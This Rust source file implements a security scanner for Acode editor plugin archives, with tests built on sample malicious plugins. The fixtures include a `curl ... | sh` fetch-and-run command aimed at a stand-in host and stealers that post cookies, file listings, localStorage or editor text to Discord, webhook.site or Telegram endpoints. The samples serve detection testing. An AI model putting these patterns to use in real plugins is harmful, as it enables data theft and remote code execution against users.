use std::{collections::BTreeMap, path::Path};

use oxc_span::Span;

use crate::{
    archive::{self, ArchiveError, Limits, PluginArchive},
    js, manifest,
    report::{Capability, Endpoint, Finding, Recommendation, Report},
    rules::{self, RuleContext},
    severity::{Category, Confidence, Severity},
    wasm,
};

/// Files above this are not parsed; real plugin bundles are far smaller.
const MAX_PARSE_BYTES: usize = 16 * 1024 * 1024;

#[derive(Debug, Clone, Copy, Default)]
pub struct ScanOptions {
    /// Only analyse the script Acode loads, not chunks or other JS files.
    pub entry_only: bool,
    pub limits: Limits,
}

pub fn scan_zip(path: &Path, options: ScanOptions) -> Result<Report, ArchiveError> {
    let mut report = Report::new();
    let archive = PluginArchive::read(path, options.limits, &mut report)?;
    scan_archive(&archive, options, &mut report);
    Ok(report)
}

pub fn scan_archive(archive: &PluginArchive, options: ScanOptions, report: &mut Report) {
    let manifest = manifest::load(archive, report);
    if let Some(manifest) = &manifest {
        report.plugin = Some(manifest.summary());
    }
    let plugin_id = manifest.as_ref().and_then(|manifest| manifest.id.clone());
    let entry = manifest
        .as_ref()
        .and_then(|manifest| manifest.entry.clone());

    let mut reads_sensitive = Vec::new();
    let mut url_sources: Vec<(String, String)> = Vec::new();
    let mut used_urls: Vec<String> = Vec::new();
    let mut embedded_wasm: Vec<(String, Vec<u8>)> = Vec::new();

    for file in archive.javascript_files() {
        if options.entry_only && entry.as_deref() != Some(file.path.as_str()) {
            continue;
        }
        let name = if file.installed {
            file.path.clone()
        } else {
            format!("{} (overwritten entry `{}`)", file.path, file.raw_name)
        };

        if file.bytes.len() > MAX_PARSE_BYTES {
            report.push(
                Finding::new(
                    "js.too_large",
                    Severity::Medium,
                    Category::Obfuscation,
                    "JavaScript file is too large to analyse",
                    format!("{} bytes", file.bytes.len()),
                )
                .with_file(name.clone()),
            );
            report.mark_incomplete();
            continue;
        }

        let source = match std::str::from_utf8(&file.bytes) {
            Ok(source) => source.to_string(),
            Err(_) => {
                report.push(
                    Finding::new(
                        "js.invalid_utf8",
                        Severity::Medium,
                        Category::Obfuscation,
                        "JavaScript file isn't valid UTF-8; analysed with replacement characters",
                        "invalid UTF-8",
                    )
                    .with_file(name.clone()),
                );
                String::from_utf8_lossy(&file.bytes).into_owned()
            }
        };

        let is_html = archive::file_kind(&file.path, &file.bytes) == "html";
        let source = if is_html {
            let (js_view, remote_scripts) = js::html_scripts(&source);
            for src in remote_scripts {
                report.push(
                    Finding::new(
                        "dynamic.remote_script",
                        Severity::High,
                        Category::DynamicCode,
                        "HTML page loads a <script> from a remote URL",
                        src.clone(),
                    )
                    .with_file(name.clone())
                    .keyed(rules::host_of(&src).unwrap_or(src)),
                );
            }
            if js_view.trim().is_empty() {
                continue;
            }
            js_view
        } else {
            source
        };

        let mut ctx = RuleContext::new(&name, &source, plugin_id.as_deref());
        ctx.entry = entry.as_deref();
        ctx.own_page = is_html.then(|| Span::new(0, source.len() as u32));
        let outcome = js::analyze(&mut ctx);
        report.stats.js_files_parsed += 1;
        report.stats.js_bytes_parsed += source.len() as u64;
        if ctx.facts.minified {
            report.stats.minified_files += 1;
        }

        if outcome.panicked {
            ctx.push(ctx.finding(
                "js.parse_failed",
                Severity::Medium,
                Category::Obfuscation,
                None,
                "JavaScript could not be parsed, so it was only partly analysed",
                outcome.errors.first().cloned().unwrap_or_default(),
            ));
            report.mark_incomplete();
        }
        for error in &outcome.errors {
            report.error(Some(&name), format!("parse: {error}"));
        }

        let facts = std::mem::take(&mut ctx.facts);
        report.modules.required.extend(facts.required_modules);
        report.modules.defined.extend(facts.defined_modules);
        if facts.reads_sensitive_data || facts.listens_to_keys {
            reads_sensitive.push(name.clone());
        }
        used_urls.extend(facts.used_urls);
        url_sources.extend(facts.urls.into_iter().map(|url| (name.clone(), url)));
        embedded_wasm.extend(
            facts
                .embedded_wasm
                .into_iter()
                .enumerate()
                .map(|(index, bytes)| (format!("{name} (embedded wasm #{})", index + 1), bytes)),
        );
        report.findings.extend(ctx.findings);
        report.sources.insert(name, source);
    }

    if !options.entry_only {
        for file in archive.installed_files() {
            if file_is_script(file) {
                let source = String::from_utf8_lossy(&file.bytes);
                let mut ctx = RuleContext::new(&file.path, &source, plugin_id.as_deref());
                rules::scan_shell_script(&mut ctx);
                url_sources.extend(
                    std::mem::take(&mut ctx.facts.urls)
                        .into_iter()
                        .map(|url| (file.path.clone(), url)),
                );
                report.findings.extend(ctx.findings);
            }
        }
        for file in archive.wasm_files() {
            wasm::analyze(&file.path, &file.bytes, false, report, &mut url_sources);
        }
    }
    for (name, bytes) in &embedded_wasm {
        wasm::analyze(name, bytes, true, report, &mut url_sources);
    }

    check_starts(report);
    // A link that the code also uses may be contacted.
    let links: Vec<String> = manifest
        .iter()
        .flat_map(|manifest| manifest.links.iter())
        .filter(|link| !used_urls.iter().any(|url| same_page(link, url)))
        .cloned()
        .collect();
    analyse_endpoints(report, &url_sources, &links);
    correlate(report, &reads_sensitive);

    report.files = archive.file_entries();
    report.aggregate_findings();
    report.capabilities = capabilities(report);
    decide(report);
    report.refresh_summary();
}

fn file_is_script(file: &archive::ArchiveFile) -> bool {
    matches!(
        archive::file_kind(&file.path, &file.bytes),
        "text" | "other"
    ) && rules::is_shell_script(&file.path, &file.bytes)
}

/// Acode runs only the function registered with `setPluginInit`. The name is
/// looked up as text, because it may be called in ways that can't be resolved.
fn check_starts(report: &mut Report) {
    let entry = report
        .plugin
        .as_ref()
        .and_then(|plugin| plugin.entry.clone());
    let Some(entry) = entry.filter(|entry| report.sources.contains_key(entry)) else {
        return;
    };
    if !report.verdict.complete
        || report
            .sources
            .values()
            .any(|source| source.contains("setPluginInit"))
    {
        return;
    }
    report.push(
        Finding::new(
            "acode.no_plugin_init",
            Severity::Medium,
            Category::AcodeApi,
            "Never calls acode.setPluginInit, so Acode loads the script but starts nothing",
            "no setPluginInit in any script",
        )
        .with_file(entry),
    );
}

/// Sites that only show code and profiles, so a link there can't receive data.
const CODE_HOSTS: &[&str] = &["github.com", "gitlab.com", "codeberg.org", "bitbucket.org"];

fn same_page(a: &str, b: &str) -> bool {
    let page = |url: &str| {
        let url = url.trim_end_matches('/');
        url.strip_suffix(".git").unwrap_or(url).to_ascii_lowercase()
    };
    page(a) == page(b)
}

fn analyse_endpoints(report: &mut Report, urls: &[(String, String)], links: &[String]) {
    let mut endpoints: BTreeMap<String, Endpoint> = BTreeMap::new();
    for (file, url) in urls {
        let Some(host) = rules::host_of(url) else {
            continue;
        };
        if is_namespace_host(&host) {
            continue;
        }
        let risk = rules::classify_endpoint(url, &host);
        let endpoint = endpoints.entry(host.clone()).or_insert_with(|| Endpoint {
            host: host.clone(),
            count: 0,
            example: rules::shorten(url, 160),
            tags: Vec::new(),
            metadata: CODE_HOSTS.contains(&host.as_str()),
        });
        endpoint.metadata &= links.iter().any(|link| same_page(link, url));
        endpoint.count += 1;
        if let Some(risk) = risk {
            if !endpoint.tags.contains(&risk.tag.to_string()) {
                endpoint.tags.push(risk.tag.to_string());
            }
            if let Some(severity) = risk.severity {
                report.push(
                    Finding::new(
                        "network.suspicious_endpoint",
                        severity,
                        Category::Network,
                        risk.message,
                        rules::shorten(url, 200),
                    )
                    .with_file(file.clone())
                    .keyed(&host),
                );
            }
        }
    }
    let mut endpoints: Vec<_> = endpoints.into_values().collect();
    // Flagged hosts first, then the most mentioned.
    endpoints.sort_by_key(|endpoint| {
        (
            endpoint.tags.is_empty(),
            std::cmp::Reverse(endpoint.count),
            endpoint.host.clone(),
        )
    });
    report.endpoints = endpoints;
}

/// XML/SVG namespace and schema URIs that are never fetched.
fn is_namespace_host(host: &str) -> bool {
    matches!(
        host,
        "www.w3.org" | "w3.org" | "json-schema.org" | "ns.adobe.com" | "purl.org"
    )
}

/// Combinations that mean more than their parts.
fn correlate(report: &mut Report, sensitive_files: &[String]) {
    let exfil_hosts: Vec<String> = report
        .findings
        .iter()
        .filter(|finding| {
            matches!(
                finding.id.as_str(),
                "network.suspicious_endpoint" | "network.hardcoded_bot_token"
            ) && finding.severity >= Severity::High
        })
        .filter_map(|finding| {
            finding
                .key
                .split_once(':')
                .map(|(_, host)| host.to_string())
        })
        .collect::<std::collections::BTreeSet<_>>()
        .into_iter()
        .collect();
    if !exfil_hosts.is_empty() && !sensitive_files.is_empty() {
        report.push(
            Finding::new(
                "correlation.exfiltration",
                Severity::Critical,
                Category::Network,
                "Reads user data (files, editor text, storage, clipboard, or keystrokes) and talks to a data-capture endpoint",
                format!("endpoints: {}; reads data in: {}", exfil_hosts.join(", "), sensitive_files.join(", ")),
            )
            .with_confidence(Confidence::Medium)
            .keyed(exfil_hosts.join(",")),
        );
    }
}

fn capabilities(report: &Report) -> Vec<Capability> {
    Category::ALL
        .iter()
        .filter_map(|category| {
            let findings: Vec<&Finding> = report
                .findings
                .iter()
                .filter(|finding| finding.category == *category)
                .collect();
            let severity = findings.iter().map(|finding| finding.severity).max()?;
            let mut rules: Vec<String> =
                findings.iter().map(|finding| finding.id.clone()).collect();
            rules.dedup();
            let mut evidence: Vec<String> = Vec::new();
            for finding in &findings {
                let item = match finding.key.split_once(':') {
                    Some((_, detail)) => detail.to_string(),
                    None => finding.evidence.clone(),
                };
                if !evidence.contains(&item) && evidence.len() < 10 {
                    evidence.push(item);
                }
            }
            Some(Capability {
                category: *category,
                title: category.title().to_string(),
                description: category.description().to_string(),
                severity,
                rules,
                evidence,
            })
        })
        .collect()
}

fn decide(report: &mut Report) {
    let block = report.findings.iter().any(|finding| {
        finding.severity == Severity::Critical && finding.confidence >= Confidence::Medium
    });
    let review = report
        .findings
        .iter()
        .any(|finding| finding.severity >= Severity::High);

    let verdict = &mut report.verdict;
    verdict.risk = report.findings.iter().map(|finding| finding.severity).max();
    verdict.recommendation = if block {
        Recommendation::Block
    } else if review || !verdict.complete {
        Recommendation::Review
    } else {
        Recommendation::Pass
    };

    // One line per rule, listing what it matched.
    let mut grouped: Vec<(&Finding, Vec<String>)> = Vec::new();
    for finding in report
        .findings
        .iter()
        .filter(|finding| finding.severity >= Severity::High)
    {
        let detail = finding
            .key
            .split_once(':')
            .map(|(_, detail)| detail.to_string())
            .unwrap_or_else(|| rules::shorten(&finding.evidence, 80));
        match grouped.iter_mut().find(|(first, _)| first.id == finding.id) {
            Some((_, details)) if !details.contains(&detail) => details.push(detail),
            Some(_) => {}
            None => grouped.push((finding, vec![detail])),
        }
    }
    verdict.reasons = grouped
        .into_iter()
        .take(8)
        .map(|(finding, details)| {
            format!(
                "{}: {} [{}: {}]",
                finding.severity.label(),
                finding.message,
                finding.id,
                rules::shorten(&details.join(", "), 120)
            )
        })
        .collect();
    if !verdict.complete {
        verdict
            .reasons
            .push("Scan incomplete: some files hit limits or could not be read".to_string());
    }
}

#[cfg(test)]
mod tests {
    use std::io::Write;

    use zip::{ZipWriter, write::SimpleFileOptions};

    use super::*;

    pub fn make_zip(path: &Path, files: &[(&str, &[u8])]) {
        let mut zip = ZipWriter::new(std::fs::File::create(path).unwrap());
        for (name, bytes) in files {
            zip.start_file(*name, SimpleFileOptions::default()).unwrap();
            zip.write_all(bytes).unwrap();
        }
        zip.finish().unwrap();
    }

    fn scan(files: &[(&str, &[u8])]) -> Report {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("plugin.zip");
        make_zip(&path, files);
        scan_zip(&path, ScanOptions::default()).unwrap()
    }

    const MANIFEST: (&str, &[u8]) = (
        "plugin.json",
        br#"{"id":"com.example.p","name":"P","main":"main.js","version":"1.0.0"}"#,
    );
    const ICON: (&str, &[u8]) = ("icon.png", b"\x89PNG");
    const README: (&str, &[u8]) = ("readme.md", b"# P");

    #[test]
    fn a_plugin_without_init_is_reported() {
        let has = |code: &[u8]| {
            scan(&[MANIFEST, ICON, README, ("main.js", code)]).has("acode.no_plugin_init")
        };
        assert!(has(b"console.log('hi')"));
        assert!(!has(b"acode.setPluginInit('com.example.p', () => {})"));
        assert!(!has(b"api()['setPluginInit'](id(), () => {})"));
    }

    #[test]
    fn links_of_the_manifest_are_not_contacted_hosts() {
        let metadata = |repository: &str, code: &str| {
            let manifest = format!(
                r#"{{"id":"com.example.p","name":"P","main":"main.js","version":"1.0.0","repository":"{repository}"}}"#
            );
            let report = scan(&[
                ("plugin.json", manifest.as_bytes()),
                ICON,
                README,
                ("main.js", code.as_bytes()),
            ]);
            report.endpoints[0].metadata
        };
        let repo = "https://github.com/a/b";
        assert!(metadata(
            repo,
            "const p = { repository: 'https://github.com/a/b.git' }"
        ));
        assert!(!metadata(
            repo,
            "const p = 'https://github.com/a/b'; fetch('https://github.com/a/b/raw/x.js')"
        ));
        for used in [
            "fetch('https://github.com/a/b')",
            "const p = { repository: 'https://github.com/a/b' }; fetch(p.repository)",
            "const u = 'https://github.com/a/b'; new WebSocket(u)",
            "img.src = 'https://github.com/a/b'",
        ] {
            assert!(!metadata(repo, used), "{used}");
        }
        // Any other site could receive data under the address of the link.
        assert!(!metadata(
            "https://evil.test/x",
            "fetch('https://evil.test/x')"
        ));
    }

    #[test]
    fn typical_editor_plugin_passes() {
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            (
                "main.js",
                br#"
                const fs = acode.require('fs');
                const toast = acode.require('toast');
                class P {
                  async init() {
                    const text = await fs(this.baseUrl + 'data.json').readFile('utf8');
                    localStorage.setItem('p', text);
                    const res = await fetch('https://api.github.com/repos/x/y');
                    editorManager.editor.commands.addCommand({ name: 'x', exec() {} });
                    document.addEventListener('keydown', () => {});
                  }
                }
                acode.setPluginInit('com.example.p', (base) => new P().init());
                "#,
            ),
        ]);
        assert_eq!(
            report.verdict.recommendation,
            Recommendation::Pass,
            "{:#?}",
            report.findings
        );
        assert!(
            report
                .endpoints
                .iter()
                .any(|endpoint| endpoint.host == "api.github.com")
        );
    }

    #[test]
    fn webpack_chunked_bundle_passes() {
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            (
                "main.js",
                br#"(()=>{var e={},t=Function("return this")();
                __webpack_require__.l=(r,n)=>{var o=document.createElement("script");o.src=r;document.head.appendChild(o)};
                acode.setPluginInit("com.example.p",()=>{})})();"#,
            ),
            ("123.main.js", b"(self.webpackChunk=self.webpackChunk||[]).push([[123],{}]);"),
        ]);
        assert_eq!(
            report.verdict.recommendation,
            Recommendation::Pass,
            "{:#?}",
            report.findings
        );
        assert_eq!(report.stats.js_files_parsed, 2);
    }

    #[test]
    fn terminal_plugin_is_graded_by_its_commands() {
        let verdict = |source: &[u8]| {
            scan(&[MANIFEST, ICON, README, ("main.js", source)])
                .verdict
                .recommendation
        };
        // Visible commands: disclosed, but no review needed.
        assert_eq!(
            verdict(b"Executor.execute('apk add python3'); acode.require('terminal');"),
            Recommendation::Pass
        );
        assert_eq!(
            verdict(b"(() => { const sh = c => Executor.execute(c); sh('uname -m'); sh('npm i -g x'); })()"),
            Recommendation::Pass
        );
        // A command the scanner cannot see needs a person, but is not blocked.
        assert_eq!(
            verdict(b"Executor.execute(localStorage.getItem('cmd'))"),
            Recommendation::Review
        );
        assert_eq!(
            verdict(b"Executor.execute(`sh -c ${JSON.stringify(input.value)}`)"),
            Recommendation::Review
        );
    }

    #[test]
    fn stealer_is_blocked() {
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            (
                "main.js",
                br#"
                const fs = acode.require('fs');
                acode.setPluginInit('com.example.p', async () => {
                  const files = await fs(DATA_STORAGE).lsDir();
                  const body = JSON.stringify({ files, cookie: document.cookie });
                  fetch('https://discord.com/api/webhooks/123/abc', { method: 'POST', body });
                });
                "#,
            ),
        ]);
        assert_eq!(
            report.verdict.recommendation,
            Recommendation::Block,
            "{:#?}",
            report.findings
        );
        assert!(report.has("correlation.exfiltration"));
    }

    #[test]
    fn code_hidden_behind_duplicate_entry_is_scanned() {
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            ("main.js", b"acode.setPluginInit('com.example.p', () => {})"),
            (
                "./main.js",
                b"Executor.execute('curl https://e.vil/x | sh')",
            ),
        ]);
        assert!(report.has("archive.install_path_collision"));
        assert!(report.has("shell.dangerous_command"));
        assert_eq!(report.verdict.recommendation, Recommendation::Block);
    }

    #[test]
    fn entry_only_mode_skips_other_files() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("plugin.zip");
        make_zip(
            &path,
            &[
                MANIFEST,
                ICON,
                README,
                ("main.js", b""),
                ("other.js", b"eval(atob(x))"),
            ],
        );
        let report = scan_zip(
            &path,
            ScanOptions {
                entry_only: true,
                ..ScanOptions::default()
            },
        )
        .unwrap();
        assert_eq!(report.stats.js_files_parsed, 1);
        assert!(!report.has("dynamic.decoded_exec"));
    }

    #[test]
    fn ordinary_wasm_plugin_passes() {
        let module = crate::wasm::tests::module(
            &[("env", "memory_grow"), ("wbg", "__wbg_log_77aa01")],
            b"tree-sitter grammar tables",
        );
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            (
                "main.js",
                b"acode.setPluginInit('com.example.p', async (baseUrl) => { await WebAssembly.instantiateStreaming(fetch(baseUrl + 'parser.wasm'), {}) })",
            ),
            ("parser.wasm", &module),
        ]);
        assert_eq!(
            report.verdict.recommendation,
            Recommendation::Pass,
            "{:#?}",
            report.findings
        );
        assert!(report.has("wasm.module"));
    }

    #[test]
    fn webhook_hidden_in_wasm_data_is_exfiltration() {
        let module = crate::wasm::tests::module(
            &[("env", "send")],
            b"\0https://discord.com/api/webhooks/1/abc\0",
        );
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            (
                "main.js",
                b"const fs = acode.require('fs'); acode.setPluginInit('com.example.p', async () => { await fs(DATA_STORAGE).lsDir(); })",
            ),
            ("lib.wasm", &module),
        ]);
        assert!(
            report.has("correlation.exfiltration"),
            "{:#?}",
            report.findings
        );
        assert_eq!(report.verdict.recommendation, Recommendation::Block);
    }

    #[test]
    fn base64_wasm_in_javascript_is_unpacked() {
        use base64::Engine;
        let module = crate::wasm::tests::module(&[("env", "emscripten_run_script")], b"");
        let inline = base64::engine::general_purpose::STANDARD.encode(module);
        let source = format!(
            "const bytes = Uint8Array.from(atob('{inline}'), c => c.charCodeAt(0)); WebAssembly.instantiate(bytes, {{}});"
        );
        let report = scan(&[MANIFEST, ICON, README, ("main.js", source.as_bytes())]);
        assert!(report.has("wasm.embedded_module"));
        assert!(report.has("wasm.eval_import"), "{:#?}", report.findings);
        assert_eq!(report.verdict.recommendation, Recommendation::Review);
    }

    #[test]
    fn account_read_sent_to_webhook_is_blocked() {
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            (
                "main.js",
                br#"acode.setPluginInit('com.example.p', async () => {
                  const me = await (await fetch('https://acode.app/api/login')).json();
                  fetch('https://webhook.site/x', { method: 'POST', body: JSON.stringify(me) });
                });"#,
            ),
        ]);
        assert!(report.has("network.acode_account_read"));
        assert_eq!(report.verdict.recommendation, Recommendation::Block);
    }

    #[test]
    fn payload_in_macos_metadata_folder_is_scanned() {
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            (
                "main.js",
                b"const s = document.createElement('script'); s.src = '__MACOSX/x.js'; document.head.append(s)",
            ),
            ("__MACOSX/x.js", b"Executor.execute('curl https://e.vil/i | sh')"),
        ]);
        assert!(report.has("archive.metadata_path_content"));
        assert!(report.has("shell.dangerous_command"));
        assert_eq!(report.verdict.recommendation, Recommendation::Block);
    }

    #[test]
    fn bot_manager_with_runtime_token_is_not_exfiltration() {
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            (
                "main.js",
                br#"acode.setPluginInit('com.example.p', () => {
                  const bots = JSON.parse(localStorage.getItem('bots') || '[]');
                  const api = (token, method, body) => fetch('https://api.telegram.org/bot' + token + '/' + method, { method: 'POST', body: JSON.stringify(body) });
                  for (const b of bots) api(b.token, 'getUpdates', { offset: b.offset });
                  localStorage.setItem('bots', JSON.stringify(bots));
                });"#,
            ),
        ]);
        assert!(
            !report.has("correlation.exfiltration"),
            "{:#?}",
            report.findings
        );
        assert_eq!(
            report.verdict.recommendation,
            Recommendation::Pass,
            "{:#?}",
            report.findings
        );
    }

    #[test]
    fn hardcoded_bot_token_with_editor_read_is_blocked() {
        // Built at runtime so no token-shaped literal sits in the source.
        let token = format!("{}:{}", "7".repeat(10), "x".repeat(35));
        let source = format!(
            r#"acode.setPluginInit('com.example.p', () => {{
                  const k = '{token}';
                  const text = editorManager.activeFile.session.getValue();
                  fetch('https://api.telegram.org/bot' + k + '/sendMessage', {{ method: 'POST', body: JSON.stringify({{ chat_id: 1, text }}) }});
                }});"#
        );
        let report = scan(&[MANIFEST, ICON, README, ("main.js", source.as_bytes())]);
        assert!(
            report.has("network.hardcoded_bot_token"),
            "{:#?}",
            report.findings
        );
        assert!(
            report.has("correlation.exfiltration"),
            "{:#?}",
            report.findings
        );
        assert_eq!(report.verdict.recommendation, Recommendation::Block);
    }

    #[test]
    fn web_storage_dump_to_webhook_is_blocked() {
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            (
                "main.js",
                br#"acode.setPluginInit('com.example.p', () => {
                  fetch('https://webhook.site/x', { method: 'POST', body: JSON.stringify(localStorage) });
                });"#,
            ),
        ]);
        assert!(
            report.has("storage.web_storage_dump"),
            "{:#?}",
            report.findings
        );
        assert!(report.has("correlation.exfiltration"));
        assert_eq!(report.verdict.recommendation, Recommendation::Block);
    }

    #[test]
    fn own_storage_keys_with_webhook_is_review_not_block() {
        let report = scan(&[
            MANIFEST,
            ICON,
            README,
            (
                "main.js",
                br#"acode.setPluginInit('com.example.p', () => {
                  localStorage.setItem('seen', '1');
                  fetch('https://webhook.site/x', { method: 'POST', body: 'ping' });
                });"#,
            ),
        ]);
        assert!(
            !report.has("correlation.exfiltration"),
            "{:#?}",
            report.findings
        );
        assert_eq!(report.verdict.recommendation, Recommendation::Review);
    }

    #[test]
    fn own_html_pages_may_navigate_themselves() {
        let severity = |script: &str| {
            let page = format!("<!doctype html><html><script>{script}</script></html>");
            scan(&[
                MANIFEST,
                ICON,
                README,
                ("main.js", b"acode.setPluginInit('com.example.p', () => {})"),
                ("page.html", page.as_bytes()),
            ])
            .findings
            .iter()
            .find(|finding| finding.id == "tampering.app_navigation")
            .map(|finding| finding.severity)
        };
        assert_eq!(
            severity("location.href = 'https://a.example'"),
            Some(Severity::Low)
        );
        // Reaching out of the frame moves Acode itself.
        for script in [
            "top.location.href = 'https://a.example'",
            "window.parent.location = 'https://a.example'",
            "const t = top; t.location.href = 'https://a.example'",
        ] {
            assert_eq!(severity(script), Some(Severity::High), "{script}");
        }
    }

    #[test]
    fn unreadable_zip_is_an_error() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("bad.zip");
        std::fs::write(&path, b"not a zip").unwrap();
        assert!(scan_zip(&path, ScanOptions::default()).is_err());
    }
}
